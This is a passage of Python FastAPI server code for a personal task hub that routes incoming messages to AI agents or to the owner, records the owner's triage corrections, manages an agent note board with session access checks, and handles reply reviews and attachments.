        # ...the task's one agent, as an arrival's is: work judged quick runs on its light gear (brainroute), never a warm agent first
        try:
            session = general.start_session(store, tid, model=body.model, pick=body.pick or card or None, actor=ACTOR)
        except (ValueError, RuntimeError) as e:
            raise HTTPException(422, str(e))
        # The source messages and their files are injected by GeneralSession.send_prompt.  On a
        # new conversation the task summary is the first ask; on an existing conversation only
        # an explicit new instruction is sent, so clicking twice cannot duplicate the task.
        history = general.history(store, tid)
        typed = prompt = str(body.instruction or '').strip()
        files = list(body.files or [])
        if not prompt and not history:
            prompt = str(task.get('Summary') or task.get('Title') or '').strip()
            from .store import files_of
            files = files or files_of(task)            # ...the ask's own files with it: the turn names them (send_prompt's attachments)
            # ...and a task triage left to the owner is the agent's now: its Summary said "Alex makes both changes by hand", and the agent
            # the owner sent it to read that as its orders and did nothing (the overnight run, 2026-11-03)
            if (was not in task_kinds.AGENT or body.handed) and prompt: prompt += '\n\n' + HANDED_OVER
        # ...the Summary is Taskuary's brief, never the owner's words: pressed with nothing typed, the pane drew it under YOU (2026-11-03)
        # ...marked opening until its turn has run, as Continue's is: answered before the turn takes the session, the page read an idle
        # session with nothing said, drew no Starting… and never polled (2026-11-04)
        # ...HIS WORDS TAKE THE ROAD EVERY LINE HE TYPES TAKES (general.take_line; the owner, 2026-11-30: a line typed on an item started its task
        # with the whole view gone for seconds): kept and heard, the turn at work under it, BEFORE this answers - the page opens the task on a chat
        # that already holds his line, under the name it drew it by (`line_id`), and the turn runs behind the answer
        if prompt and typed and not body.app_words:
            general.take_line(store, tid, typed, files or None, ACTOR, line_id=body.line_id, wait=False)
        elif prompt:
            def turn():
                brief = not typed or body.app_words
                try: session.send_prompt(prompt, attachments=files or None, brief=brief)     # ...his files ride as the turn's own (send_prompt's attachments)
                finally: turnend.unstart(store, tid)
            # ...and what opens its chat with its turn starting under it are written BEFORE this answers, as Trust's start is (turnend.start):
            # written by the turn behind the answer, they landed above a turn the page already drew and pushed it down (a walk, 2026-12-05)
            from . import chatlog
            chatlog.opener(store, tid); turnend.start(store, tid)
            background.add_task(turn)
        # the same four words every door speaks (PW-209): a reused conversation is not a new start
        # ...`turn`: work was given to it, not a chat merely opened
        return {'dispatch': 'assistant', 'agent': session.provider, 'model': session.model, 'started': not had_session, 'existing': had_session, 'turn': bool(prompt),
                'taskId': tid, 'ref': task_ref(tid), 'session': session.info(tail=3)}

    agent = body.agent or hub_agents.coding_role(store)
    if not store.get_agent(agent): raise HTTPException(422, f'unknown agent: {agent}' if agent else 'no coding agent is set up to take it')
    # THE BRAIN TRAVELS WITH THE ROLE. This called start_session without it, so a picked CLI got as
    # far as the door and no further: "chose devin from start coding agent screen but it started
    # claude code" (the owner, 2026-09-22). agent = who works it, brain = what runs it.
    if body.brain: store.keep_picked(tid, f'cli:{body.brain}', body.model)
    # ...a coding CLI is told his files under his words, the block built for its prompt from the field (general.with_files)
    ses = start_session(store, tid, agent, body.model, general.with_files(body.instruction or '', body.files) if body.files else body.instruction, brain=body.brain)
    existing = bool((ses or {}).get('existing'))
    return {'dispatch': 'session', 'agent': agent, 'brain': body.brain, 'model': body.model, 'started': not existing, 'existing': existing,
            'turn': (ses or {}).get('turn', not existing),
            'accepted': (ses or {}).get('accepted'),      # the prompt was submitted, not merely typed (PW-209)
            'taskId': tid, 'ref': task_ref(tid), 'session': ses}

@app.post('/api/messages/{mid}/dispatch')
def dispatch_message(mid: int, body: DispatchBody, background: BackgroundTasks):
    """Hand a timeline item to the explicitly selected agent type."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    requested = str(body.kind or '').lower()
    # A named CLI agent is itself an explicit coding choice for old API clients. With neither a
    # kind nor an agent, guessing from triage is exactly the bug this endpoint must prevent.
    if not requested and not body.agent:
        raise HTTPException(422, 'Choose an agent type: general or coding')
    _learn_promotion(m, background, body.standing)
    verdict, route_id = operations.verdict_of_message(store, m)
    # ...a coding one with developer mode off is a general agent's (_dispatch_one says the same for a task that is not already coding)
    want = requested if requested in task_kinds.AGENT else 'coding'
    if want == 'coding' and not hub_agents.developer_mode(store): want = 'general'
    if why := _no_brain(store.get_task(m['TaskId']) if m.get('TaskId') else None, body, want): _start_refused(m.get('TaskId'), body, why)
    tid = m.get('TaskId') or task_from_message(store, mid, ACTOR, want)
    try:
        out = _dispatch_task_to_its_agent(tid, body, background)
        operations.record_direct(store, 'task.create_from_message', mid, {'kind': want}, ACTOR,
                                 {'taskId': tid, 'dispatch': out.get('dispatch')}, verdict=verdict, route_id=route_id)
        return out
    except HTTPException as e:
        reason = str(e.detail or '')
        # This is a decision, not a failed action. The message may only just have become a task,
        # so return its id and let the card ask which repo before resuming the same dispatch.
        from . import funnel
        if e.status_code == 422 and funnel.needs_repo(e):
            funnel.hold_for_repo(store, tid, reason)
            return {'dispatch': 'needs_repo', 'started': False, 'existing': False, 'agent': body.agent or hub_agents.coding_role(store), 'taskId': tid,
                    'ref': task_ref(tid), 'reason': reason}
        raise

def _learn_promotion(m: dict, background, standing: bool = False):
    """A FILED message the owner promotes by hand is a triage miss in the other direction -
    fyi was the wrong call. The under-reach lessons matter as much as the over-reach ones.

    Promotion used to go only to the AI distillation pass. That made the button claim less than
    it did, while Settings -> Memory showed no evidence that the click had been learned. Save the
    concrete, scoped verdict first; LEARNED.md can then distill its general shape like every other
    owner correction. A positive verdict is evidence, never a hard rule that every similar message
    must become work.
    """
    # A REPORT RUN is one run, not a kind of mail. Its subject is the same every day, so a topic-scoped 'MADE A TASK' note turned
    # the owner sending Monday's run to an agent into a standing order that every later run was a task (the owner, 2026-09-30:
    # "i sent it to agent yesterday but now everyday it's being sent there"). What a report should do each run is the report's
    # own routing, and that is the owner's to set there. So a run is one-off unless the owner says `standing`.
    if m.get('Channel') == 'report' and not standing: return None
    if m.get('TaskId') or m.get('Status') != 'filed': return None
    em, topic = (m.get('FromEmail') or '').lower(), _topic_key(m)
    if not (em or topic): return None
    # ...what it says about the owner, in words, or nothing (learning.teach, 2026-10-27): a positive verdict is evidence, never a rule
    # ...with what triage had made of it (an FYI's Should be a task, the owner 2026-10-29): Not a task's lesson the other way round, so the
    # line says what this kind of mail is to the owner, and triage reads it on the next one like it
    from .ingest import earlier_verdict
    src, why = f"msg{m['MessageId']}", earlier_verdict(store, m, m['MessageId'])['why']
    learning.teach_soon(store, 'made_task', src, _verdict_facts(m, said=f'triage had filed it for information only - "{why}"' if why else ''),
                           'subject' if topic else 'sender', topic or em, background=background)
    return src

# WHICH ROAD IT SHOULD HAVE TAKEN. The Triage tab shows the five roads and says "correcting this
# teaches it" - and there was nothing to click. A correction here is worth more than any other
# signal the funnel gets: it is the owner looking at one real message and saying what should have
# happened to it. So it does BOTH halves - it puts the message on the road it should have taken,
# and it writes the verdict down where the next classification will read it.
ROADS = {'fyi': 'nothing to do', 'reply': 'a sentence settles it', 'coding': 'an agent on a keyboard',
         'general': 'talk it through with the assistant', 'task': 'yours - nothing works it'}


class ReclassifyBody(BaseModel):
    road: str                       # fyi | reply | coding | general | task
    agent: str | None = None        # the ROLE that works it
    brain: str | None = None        # WHICH CLI runs it - blank means the brain settings name


def _teach_reclassify(m: dict, was: str, road: str, background) -> str:
    """The correction as EVIDENCE, not as a rule. Keyed to the topic where there is one and to the
    sender otherwise - never to the sender alone on a channel with no address, which is how one
    verdict about one message becomes a policy about a person (see file_message)."""
    em, topic = (m.get('FromEmail') or '').lower(), _topic_key(m)
    if not (em or topic): return ''
    src = f"msg{m['MessageId']}"
    said = f'triage called it {was or "unclassified"}; the owner reclassified it as {road} - {ROADS[road]}'
    learning.teach_soon(store, f'road_{road}', src, _verdict_facts(m, said=said), 'subject' if topic else 'sender', topic or em,
                           background=background)
    return src


def _road_head(road: str) -> str:
    "A road in the route record's own words (categories.route_head): the record leads with whose the work is."
    from .categories import route_head
    return route_head({'fyi': 'fyi', 'reply': 'reply_only'}.get(road, 'task'), road)


def _road_now(m: dict) -> str:
    """What the funnel decided, read the way the panel reads it (FeedView roadOf)."""
    routes = store.message_routes(m['MessageId']) or []
    reason = str((routes[-1] if routes else {}).get('Reason') or '')
    from .categories import route_intent
    said = route_intent(reason)
    if said == 'fyi': return 'fyi'
    if said == 'reply_only': return 'reply'
    kind = str((store.get_task(m['TaskId']) or {}).get('Kind') or '') if m.get('TaskId') else ''
    if kind in ('coding', 'task'): return kind
    return 'general' if m.get('TaskId') else ''


@app.post('/api/messages/{mid}/reclassify')
def reclassify_message(mid: int, body: ReclassifyBody, background: BackgroundTasks = None):
    """Put this message on the road it should have taken, and remember that triage was wrong.

    Not a relabel: each road is the same action its own button performs, so reclassifying to
    coding really starts the agent and reclassifying to fyi really drops the task. Saying it
    without doing it would leave the funnel and the record disagreeing, which is the failure this
    whole panel exists to prevent."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    road = str(body.road or '').lower()
    if road not in ROADS: raise HTTPException(422, f'unknown road: {body.road!r} - one of {", ".join(ROADS)}')
    was = _road_now(m)
    if was == road: return {'ok': True, 'road': road, 'changed': False, 'was': was}
    src = _teach_reclassify(m, was, road, background)
    store.audit('message', mid, 'reclassified', ACTOR, detail={'from': was or None, 'to': road, 'learned': src or None})
    out = {'ok': True, 'road': road, 'changed': True, 'was': was, 'learned': src or None}
    if road == 'fyi': file_message(mid, NotATaskBody(learn=False), background)     # ...taught once, as the road it should have taken
    elif road == 'reply': out['reply'] = open_reply(mid, None)
    elif road == 'coding': out['agent'] = dispatch_message(mid, DispatchBody(agent=body.agent, kind='coding'), background)
    elif road == 'general': out['chat'] = chat_message(mid, background)
    else: out['task'] = mine_message(mid, MineBody(kind='task'), background)
    # the panel reads the road off the newest route row, so the correction has to be written where
    # the verdict lives - otherwise the pill still shows what triage said; written AFTER the road's own act, whose rows
    # (a reply now handed to the task's agent: 'promoted by the owner') would otherwise be the newest
    store.add_route(mid, (store.get_message(mid) or m).get('TaskId'),
                    {'fyi': 'file', 'reply': 'reply', 'coding': 'create', 'general': 'create', 'task': 'create'}[road],
                    None, f'triage: {_road_head(road)} - you reclassified this'
                          + (f' (triage called it {_road_head(was)})' if was else '') + ' - the verdict is in memory for next time',
                    [], ACTOR)
    return out


# ── the assistant on the Timeline (assistant.py): its post and its buttons ───────────────────
@app.get('/api/assistant/ideas')
def assistant_ideas(status: str = None, mid: int = None):
    """What the assistant has said, with what became of each line - by state, or the lines of one post."""
    def row(i):
        out = assistant._public(i) | {'firstSeen': i.get('FirstSeen'), 'lastSaid': i.get('LastSaid'), 'messageId': i.get('MessageId')}
        # Preserve the historical words, but do not keep presenting a disproved "nobody replied"
        # suggestion as open. The successful Review receipt supplies the accurate ending even if
        # the external channel has not ingested our outbound copy as a message.
        if assistant.contradicts_sent_reply(store, out):
            reply = assistant.sent_reply_for(store, out)
            out['answered'] = {'at': reply.get('DecidedAt') or reply.get('CreatedAt'),
                               'text': reply.get('FinalText') or reply.get('DraftText') or ''}
        return out
    return {'data': [row(i) for i in store.list_ideas(status or None, mid)]}

class IdeaBody(BaseModel): days: int = 1; until: str = None

@app.post('/api/assistant/ideas/{iid}/{verb}')
def assistant_act(iid: int, verb: str, body: IdeaBody = None):
    """One word on one line (assistant.VERBS): task (Make a task), agent (Send to agent), dismiss (Not ours),
    snooze (Remind me - `until` a day, or `days`), done."""
    try: return assistant.act(store, iid, verb, ACTOR, days=(body.days if body else 1), until=(body.until if body else None))
    except ValueError as e: raise HTTPException(422, str(e))

# what GeneralWorkspace reads to open a chat with its question already asked (newTask.js)
ASK_TAG = 'ask:assistant'

class MineBody(BaseModel):
    # a plain task: on the owner's list, nothing working it. NOT `general` - that kind opens the
    # assistant's chat (general.GENERAL_KINDS), which is not what "this one is mine" means.
    kind: str = 'task'
    title: str | None = None        # the assistant's suggested title, accepted as-is from the panel
    standing: bool = False          # a REPORT run only: 'every run like this', not 'just this one'

@app.post('/api/messages/{mid}/mine')
def mine_message(mid: int, body: MineBody = None, background: BackgroundTasks = None):
    """"This one is mine": a real task, on my list, with no agent sent at it. A lot of mail is
    genuinely work and genuinely not an agent's - go into some web app, approve the thing - and
    filing it as "nothing to do" is a lie. It lands as a task assigned to you, which the feed
    already reads as needs-you (no run on it, not done). The day a computer-use connector exists,
    THIS is the queue it takes from."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    _learn_promotion(m, background, bool(body and body.standing))
    verdict, route_id = operations.verdict_of_message(store, m)
    want = (body.kind if body else None) or 'task'
    # A message that ALREADY has a task short-circuits task_from_message, so "this one is mine"
    # on anything triage had already opened changed nothing and taught nothing - it claimed the
    # task and left the kind exactly as the verdict it was overturning (the audit, 2026-09-11).
    # ...and an FYI kept on a CLOSED task is a task of its own: claiming the closed one said "on your list" with nothing on it (2026-12-22)
    # A concurrent press may already have moved it. Decide and link in the same transaction.
    with store.one_write():
        current = store.get_message(mid)
        if not current: raise HTTPException(404, 'message not found')
        anew = kept_closed(store, current)
        # ...a task it already has changes kind by _reclassify alone, the road that teaches what the button does (2026-12-22)
        tid = current['TaskId'] if current.get('TaskId') and not anew else task_from_message(store, mid, ACTOR, want, ACTOR, anew=anew)
    _reclassify(tid, want, background)
    from . import selfclose
    selfclose.claim(store, tid, ACTOR)
    # "mine" takes it off the AGENT's hands, so a worker on the task is precisely what it overrides
    # - the guard used to skip whenever ANY assignee existed, which meant every task triage had
    # routed (they all carry `agent:<role>`) silently ignored the owner claiming it. Only a person
    # already owning it is left alone.
    _who = str((store.get_task(tid) or {}).get('Assignee') or '')
    if not _who or _who.startswith('agent:'): store.update_task(tid, {'Assignee': ACTOR}, ACTOR)
    operations.record_direct(store, 'task.create_from_message', mid, {'kind': (body.kind if body else None) or 'task'}, ACTOR, {'taskId': tid}, verdict=verdict, route_id=route_id)
    if body and (body.title or '').strip(): store.update_task(tid, {'Title': body.title.strip()[:200]}, ACTOR); store.audit('task', tid, 'titled', ACTOR)
    store.audit('task', tid, 'mine', ACTOR, detail={'message_id': mid, 'subject': m.get('Subject')})
    return {'taskId': tid, 'ref': task_ref(tid)}

@app.post('/api/messages/{mid}/follow-up')
def follow_up_message(mid: int):
    "HIS PRESS ON A BRIEF'S FOLLOW-UP LINE, `mid` his sent message it waits on (assistant.follow_up_on): its task opens and its agent has his line."
    try: return assistant.follow_up_on(store, mid, ACTOR)
    except LookupError as e: raise HTTPException(404, str(e))

def chat_message(mid: int, background: BackgroundTasks = None):
    """The message becomes a `general` task and the assistant's chat opens on it with the question
    already asked - the road a reclassify to `general` and a `task.create_from_message` of kind
    general take. Its own door (POST /api/messages/{id}/chat, the old row panel's "Talk it through")
    went with that panel."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    _learn_promotion(m, background)
    verdict, route_id = operations.verdict_of_message(store, m)
    tid = m.get('TaskId') or task_from_message(store, mid, ACTOR, 'general', ACTOR)
    operations.record_direct(store, 'task.create_from_message', mid, {'kind': 'general'}, ACTOR, {'taskId': tid}, verdict=verdict, route_id=route_id)
    from . import selfclose
    selfclose.claim(store, tid, ACTOR)
    _reclassify(tid, 'general', background)
    t = store.get_task(tid) or {}
    # the ask tag is what GeneralWorkspace reads to open with the question instead of an empty
    # thread (website/src/newTask.js). It strips the tag as it asks, so a reload never re-asks.
    tags = [x.strip() for x in str(t.get('Tags') or '').split(',') if x.strip()]
    if ASK_TAG not in tags: store.update_task(tid, {'Tags': ','.join(tags + [ASK_TAG])}, ACTOR)
    store.audit('task', tid, 'chat', ACTOR, detail={'message_id': mid, 'subject': m.get('Subject')})
    return {'taskId': tid, 'ref': task_ref(tid), 'chat': True}

class SplitBody(BaseModel): kind: str | None = None

@app.post('/api/messages/{mid}/split')
def split_msg(mid: int, body: SplitBody = None):
    """Give this message its own task. Two unrelated asks in one chat thread are one
    conversation but two jobs, and an agent sent at the task only ever gets the first."""
    if not store.get_message(mid): raise HTTPException(404, 'message not found')
    tid = split_message(store, mid, ACTOR, (body.kind if body else None))
    from . import selfclose
    selfclose.claim(store, tid, ACTOR)
    return {'taskId': tid, 'ref': task_ref(tid)}

class HandoffBody(BaseModel):
    to: str | None = None; channel: str = 'email'; note: str | None = None
    text: str | None = None
    ask: bool = False               # Send to agent: his ask to the task's agent, which writes the forward and raises its card

# ── the agent wall (blackboard.py): what the agents leave for each other ─────────────────
class NoteBody(BaseModel):
    body: str; kind: str = 'note'; agent: str | None = None
    cwd: str | None = None; task_id: int | None = None; files: str | None = None; sid: str | None = None

def _as_stranger(request: Request):
    """A session on a task that runs as a stranger's NOW (origin.stranger, asked on this request - a teammate chat bound since its start, his
    power for it changed) reaches what a stranger's token does: a stranger's own token is refused at the door (guard.stranger_denied)."""
    from . import origin
    if guard.scope_of(cfg['server'], request.headers) == guard.AGENT and origin.stranger(store, guard.session_tid(cfg['server'], request.headers)):
        raise HTTPException(403, f'agents cannot do this: {guard.STRANGER_WHY}.')

@app.get('/api/board/notes')
def board_notes(request: Request, cwd: str = '', limit: int = 60, all: bool = False):
    """Live handoffs by default; durable note history when ``all`` is requested - a stranger's task's notes in either for
    the owner's own screen only, since a session reads this into its own context (blackboard.without_strangers)."""
    owner = guard.scope_of(cfg['server'], request.headers) == guard.OWNER
    _as_stranger(request)
    rows = (blackboard.history(store, cwd or None, limit, strangers=owner) if all
            else blackboard.live_wall(store, cwd, limit, strangers=owner))
    # `owner`: the name a note the owner wrote may carry - the wall used to hardcode one (2026-10-11)
    return {'data': rows, 'owner': store.owner()['owner'],
            'kinds': list(blackboard.KINDS), 'summary_kind': blackboard.SUMMARY}

@app.post('/api/board/notes')
def board_post(body: NoteBody, request: Request):
    # a session speaks for the task its call proves, whatever its body says - a stranger's is what keeps the note off every other session's
    # seed (blackboard.live_notes) - and only the owner signs a note as his
    owner = guard.scope_of(cfg['server'], request.headers) == guard.OWNER
    tid = body.task_id if owner else guard.session_tid(cfg['server'], request.headers)
    try:
        return blackboard.post(store, body.body, body.kind, (body.agent or ACTOR) if owner else _session_actor(request, body.agent), body.cwd or '',
                               tid, body.files or '', sid=body.sid, owner=owner)
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/board/notes/{note_id}/read')
def board_read(note_id: int, who: str = ''):
    store.mark_note_read(note_id, who or ACTOR)
    return {'ok': True}

@app.get('/api/people/pages')
def people_pages_list():
    """The pages the ledger keeps per person (people_pages.py): who, the doc name, when, how many lines."""
    from . import people_pages
    return {'data': people_pages.pages(store)}


@app.get('/api/people')
def people(limit: int = 300):
    """The address book behind every place a person is picked - looping somebody in on a reply,
    handing a task over. 60 was enough for a recency list you scroll; a box you SEARCH wants the
    whole book, so the pickers filter a wider set client-side (ui.ContactPicker)."""
    return {'data': store.people(max(1, min(int(limit), 1000)))}

@app.get('/api/people/search')
def people_search(q: str = '', channel: str = 'email', ai: bool = False):
    """Everyone known who fits what was typed - name, company, the parts of an address - ranked by how much the owner writes with
    them (peoplesearch.py). `ai=1` lets the model pick from the known people when the plain match finds nobody or the words describe
    someone ("the dynamo billing person"); the pickers ask for it on its own, after the plain answer, so typing never waits on it."""
    from . import peoplesearch
    return peoplesearch.search(store, q[:120], channel, ai=ai)

class SuggestBody(BaseModel):
    text: str = ''
    where: str = 'box'
    task_id: int | None = None
    caret: int | None = None             # where his caret stands in `text` (None: at its end)
    rank: bool = False                   # a pause in his typing: his decision-model card orders the things
    picked: list[dict] = []              # the tokens already in the box ({kind, id}): never offered again
    skip: list[list[int]] = []           # ...and where they stand ([start, end)): their words are never matched

@app.post('/api/suggest')
def suggest_chips(body: SuggestBody):
    """What he can pick under the prompt box as he types (suggest.py): {chips: [{kind, id, label, sub, span, score}], ms, ranker}. It only answers - nothing is sent, run or written; a pick is a token in his box, and Enter sends his line with it."""
    from . import suggest
    return suggest.chips(store, body.text, body.where[:20], body.task_id, caret=body.caret, rank=body.rank, picked=body.picked[:40],
                         skip=body.skip[:40])

@app.get('/api/send-targets')
def send_targets():
    """Where a report is allowed to be sent: the live channels, and the destinations known on
    each. The builder offers these and nothing else - a WhatsApp JID typed from memory is a
    report that quietly goes nowhere.

    `inboxes` names the chats Taskuary READS: never offered, and refused at the door - so a report still
    holding one from before can say so on its own card rather than in a log (the owner, 2026-09-24)."""
    targets = outbound.send_targets(store)
    can = {t['channel'] for t in targets}
    return {'data': targets, 'inboxes': {ch: sorted(v) for ch, v in outbound.input_chats(store).items() if ch in can}}

@app.post('/api/tasks/{task_id}/handoff')
def handoff(task_id: int, body: HandoffBody):
    """Hand the task to a PERSON: his own words, on the channel he picked, as ONE SEND CARD on the task (the owner, 2026-12-02: "Yes, a normal
    card") - the letter road his share takes (slots.draft), so his press sends it through verdicts.decide and what came of it is on the card;
    its task waits on them once it went (slots.settled). `ask`: his ask to the task's agent instead (general.to_agent) - it writes the
    forward and raises its card (the owner, 2026-11-27: "side model should never work in agent canvas")."""
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    text = (body.text or '').strip()
    if body.ask:
        if not body.to: raise HTTPException(422, 'who is it going to?')
        from . import general
        said = f"{buttons.label('forward')}: {body.to} by {body.channel}" + (f' - {text}' if text else '')
        try: how = general.to_agent(store, task_id, said, ACTOR, frm='owner', wait=False, built=True)
        except (ValueError, RuntimeError) as e: raise HTTPException(422, str(e))
        return {'asked': bool(how), 'taskId': task_id}
    # what goes is what the owner wrote (the spine audit, 2026-11-09) - on any channel this install can send on, a channel switched off
    # for replies off for this too (capabilities.send_refusal); a Teams hand-off with no one named goes back into the chat the task came from
    if not text: raise HTTPException(422, 'write what it says first')
    from . import capabilities, slots
    if (no := capabilities.send_refusal(store, body.channel)): raise HTTPException(422, no)
    chat = [m for m in store.list_messages(task_id) if m['Channel'] == 'teams'] if body.channel == 'teams' and not body.to else []
    to = (chat[-1].get('ConversationId') or '')[6:] if chat else body.to
    if not to: raise HTTPException(422, 'who is it going to?')
    out = slots.draft(store, task_id, text, to=to, subject=f"{task_ref(task_id)} {t.get('Title') or ''}".strip(), agent='owner', channel=body.channel)
    if not out.get('ok'): raise HTTPException(422, out.get('why') or 'the card could not be raised')
    # FORWARD ONLY (the owner, 2026-10-18): once it went, the task stays open and waits on them - never closed (slots.settled)
    env = json.loads((store.get_review(out['review_id']) or {}).get('Deliver') or '{}') or {}
    store.set_review_deliver(out['review_id'], json.dumps({**env, 'forward': True}))
    store.audit('task', task_id, 'handoff', ACTOR, detail={'to': to, 'channel': body.channel, 'review': out['review_id']})
    return {'review': out['review_id'], 'taskId': task_id}

@app.get('/api/runs/live')
def live_runs(lines: int = 3):
    """The tail of every run that is working right now - the Board renders it as a tiny
    console on each card (the full trace is on the task)."""
    out = []
    for r in store.running_runs():
        try: evs = [e for e in json.loads(r.get('TraceJson') or '[]') if e.get('kind') == 'live']
        except ValueError: evs = []                    # mid-write JSON: next poll fixes it
        out.append({'RunId': r['RunId'], 'TaskId': r['TaskId'], 'AgentName': r['AgentName'], 'kind': 'run',
                    'StartedAt': r['StartedAt'], 'idle': 0, 'files': blackboard.trace_files(r.get('TraceJson')),
                    'tail': [e['detail'] for e in evs[-max(1, min(lines, 10)):]]})
    # live pty sessions count as work in progress too - and their idle time is what says
    # whether the agent is thinking or parked at a question waiting for the owner
    for t in hub_term.live_sessions(tail=max(1, min(lines, 10))):
        if t.get('taskId'):
            # The floating guide reuses a general session, but it is app chrome rather than an
            # agent assigned to work. Do not put a duplicate of it on the Board or ring the
            # hand-raise bell while its answer is visible in the dock itself.
            if (store.get_task(t['taskId']) or {}).get('SourceRef') == 'assistant:dock': continue
            # `asking` = the session's own reading (terminal.worker_fields: a request, or the CLI's chooser on screen) - never
            # the words on its tail (2026-10-11): the hand-raise notification says "asked you something" instead of "stopped"
            out.append({'RunId': None, 'TaskId': t['taskId'], 'AgentName': t['agent'] or t['label'],
                        'kind': 'session', 'StartedAt': t['started'], 'idle': t['idle'],
                        'waiting': (w := t['waiting'] if t.get('waiting') is not None else t['idle'] >= hub_term.IDLE_WAITING), 'phase': t.get('phase'),
                        'asking': (ask := bool(w) and t.get('state') == 'asking'),
                        # ...and the ONE sentence for the state (lanes.json via workerstate.says), so the card, the
                        # Wall and the hand-raise ping read it instead of composing their own from `asking`
                        'request': t.get('request'), 'state': (sub := _workerstate().sub_state(bool(w), ask, t.get('request'))),
                        'line': _workerstate().says(sub, task_kinds.shown(t), (t.get('request') or {}).get('text')) if sub else None,
                        'Title': (store.get_task(t['taskId']) or {}).get('Title') or '',
                        'files': t.get('files') or [], 'tail': t.get('tail') or [],
                        # ...and what its last turn SAID, whole (workerstate.status): a chat card showed its tail's last line - "Alex", the
                        # sign-off of the reply it drafted - for the answer (email walk 2026-10-29)
                        'said': (_workerstate().status(store, t['taskId']).get('said') or '') if w else '',
                        'cli': t.get('cli'), 'work': t.get('work')})     # the CLI it runs; said and did (witness.py) - the card's pane
    return {'data': out}

@app.get('/api/runs/{run_id}')
def get_run(run_id: int):
    r = store.get_run(run_id)
    if not r: raise HTTPException(404, 'run not found')
    return r

@app.get('/api/reviews')
def reviews(request: Request, status: str = None):
    from .verdicts import context_moved
    rows = store.list_reviews(status)
    # ...a session reads its own task's drafts, never every task's (guard.own_only; the owner's page reads them all, as ever)
    if (only := guard.own_only(cfg['server'], request.headers, store.get_setting('assistant_dock_task_id'))) is not None:
        rows = [r for r in rows if r.get('TaskId') == only]
    memo, many = {}, len(outbound.mailboxes(store)) > 1
    for r in rows:
        r['CanSend'], r['SendBlock'] = _review_send_state(memo, r)
        r['Connect'] = _review_connect(memo, r)
        r['From'], r['Moves'] = outbound.shown_from(store, r, many), hub_ws.press_moves(store, r)      # ...and where his press moves its task
        moved, latest = context_moved(store, r)          # material change only (PW-240), never a polling timestamp
        r['Stale'] = bool(moved)
        if r['Stale'] and latest:
            r['LatestMessageId'] = latest.get('MessageId')
            r['LatestPreview'] = str(latest.get('BodyText') or '')[:1500]
            r['LatestSentAt'] = latest.get('SentAt')
    from . import card
    return {'data': card.views(store, rows)}

@app.post('/api/reviews/{rid}/attachment')
async def review_attach(rid: int, request: Request, name: str = ''):
    """Put a file on a pending reply. The bytes are the raw body (no multipart dependency, like the
    waiting room's images); `name` is what the recipient will see it called."""
    from . import verdicts
    data = await request.body()
    try: out = await run_in_threadpool(verdicts.attach, store, rid, name or 'attachment', data, ACTOR)      # it writes: off the loop
    except ValueError as e: raise HTTPException(422, str(e))
    _owners(rid); return out

@app.api_route('/api/reviews/{rid}/attachment', methods=['GET', 'HEAD'])      # HEAD: what the page asks before it saves (fileSave.saveFile)
def review_attachment_read(rid: int, name: str, request: Request, download: bool = False, preview: bool = False, sheet: str = '', to: str = ''):
    """A file on a pending reply, read back for its preview (the owner, 2026-11-05: "can't click the file"): only one named in that reply's
    envelope, from the path it was stored at - never a path from the request. Served as every file route serves it (_serve_file): it handed
    the page a workbook's bytes where it asked for its preview, and a 15,018-row sheet read "This sheet is empty." (2026-11-17)"""
    import os
    from . import outputs, verdicts
    rv = store.get_review(rid)
    if not rv: raise HTTPException(404, 'no such reply')
    env = verdicts._envelope(rv)
    f = next((x for x in (env.get('attachments') or []) if x.get('name') == name), None)
    if not f or not f.get('path') or not os.path.isfile(f['path']): raise HTTPException(404, 'that file is not on this reply')
    if not to and (got := _signed_for_owner(request, Path(f['path']), name, download)): return got
    return _serve_file(Path(f['path']), name, outputs.content_type(name), download, preview, sheet, f'reply {rid} file', to)

@app.delete('/api/reviews/{rid}/attachment')
def review_detach(rid: int, name: str):
    from . import verdicts
    try: out = verdicts.detach(store, rid, name, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    _owners(rid); return out

def _card_now(out, rid: int):
    """A press's answer carries its card as it now IS: its view (card.view) and its chat row as the chat serves it, under the task's `n`
    (chatlog.pressed_row) - the page settles that row in its one copy and nothing is read after it to draw it."""
    from . import card, chatlog
    if isinstance(out, dict) and (rv := store.get_review(rid)): out['view'] = card.view(store, rv); out['row'] = chatlog.pressed_row(store, rv, out['view'])
    return out


PRESS_LOOKS = 0.02       # seconds between looks at a card's own row while its press runs
_PRESSES = ThreadPoolExecutor(max_workers=16, thread_name_prefix='press')

@app.post('/api/reviews/{rid}/decide')
def decide(rid: int, body: DecideBody, request: Request = None):
    """The desk's press on review `rid` - the one press road every surface takes (card.press -> press_review) - answered with the card as it
    now IS (_card_now).

    A PRESS WHOSE ACT LEAVES THE COMPUTER NEVER HOLDS HIS SCREEN ON IT (the owner's log, 2026-12-09: a Send held its request 4.3 s at the
    median, 301 s at worst). A page that reads its cards' rows as they change says so (`Prefer: respond-async`, RFC 7240), and is answered
    the moment the card's own row reads running - the stored claim (card.state_of: a Send's DeliveryClaim, an act's started mark) - with that
    row. The act goes on on its worker, exactly as it would have on the request; WHAT CAME OF IT IS THE CARD'S ROW, written by the act's own
    road (verdicts), pushed as every row change is and served by the normal read. Nothing of a press is kept in memory: a restart under one
    is the claim the next start already tells (verdicts.cut_acts, the delivery's own check). What is refused before the claim - a blank, a
    card changed since it was shown, a second press - is this request's own answer, as ever."""
    if body.always and request is not None: _owner_only(request, 'Only the owner can save permissions')
    if request is None or 'respond-async' not in str(request.headers.get('prefer') or '').lower(): return _card_now(press_review(store, rid, body), rid)
    from . import card
    st, behind = store, threading.Event()
    def act():
        try:
            out = press_review(st, rid, body)
            if behind.is_set(): _end_watch(WATCH_ENDS.match(request.url.path))       # ...a move ends a watch as it ends (watch_ends), its answer gone first
            return out
        except Exception as e:
            if not behind.is_set(): raise
            logger.exception(f'rv{rid}: the press went on behind its answer and broke - {e}')
            # ...AND ITS CARD SAYS SO (locked rule 2: a failed execution stays on its card, with the way past it): only logged, the page kept
            # "working" for good. Kept as every failed act is (review_act_failed, which pushes the row) where its own road wrote no failure
